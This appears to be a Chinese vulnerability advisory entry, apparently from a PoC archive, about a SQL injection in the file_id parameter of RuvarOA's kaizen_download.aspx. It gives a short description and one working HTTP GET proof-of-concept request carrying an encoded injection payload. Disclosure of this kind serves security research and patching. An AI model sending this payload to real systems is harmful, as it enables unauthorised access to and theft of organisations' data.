---
title: RuvarOA kaizen_download.aspx文件file_id参数-SQL注入
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: RuvarOA
published: '2021-01-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-538.html
biupoc_url: https://poc.biu.life/ti/bt1FKs3NqTKgzMI0G_DJtKAw95HynUmDK7mS_qsKJj-cXqjdmHZcWOfvBju2XficlJb7qc9vGYScWyrJMuYsB6EQQIs2MrIJRhxAg7Z4I5C6uw
references:
- https://www.ddpoc.com/DVB-2021-538.html
---

# RuvarOA kaizen_download.aspx文件file_id参数-SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bt1FKs3NqTKgzMI0G_DJtKAw95HynUmDK7mS_qsKJj-cXqjdmHZcWOfvBju2XficlJb7qc9vGYScWyrJMuYsB6EQQIs2MrIJRhxAg7Z4I5C6uw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：RuvarOA
- **收录日期**：2021-01-19
- **PoC 状态**：Public

## 描述

【漏洞对象】RuvarOA 【漏洞描述】RuvarOA璐华OA协同办公平台/CorporateCulture/kaizen_download.aspx文件的file_id参数存在sql注入，可造成数据泄露，甚至服务器被入侵。

## PoC

```http
GET /CorporateCulture/kaizen_download.aspx?file_id=1%27%29%20and%20%28select%20sys.fn_varbintohexstr(hashbytes(%27MD5%27,%27115514%27))%29%3E0-- HTTP/1.1
```

独立文件：[`pocs/2021/2021_ruvaroa-kaizen-download-aspx文件file-id参数-sql注入.http`](../../pocs/2021/2021_ruvaroa-kaizen-download-aspx文件file-id参数-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-538.html
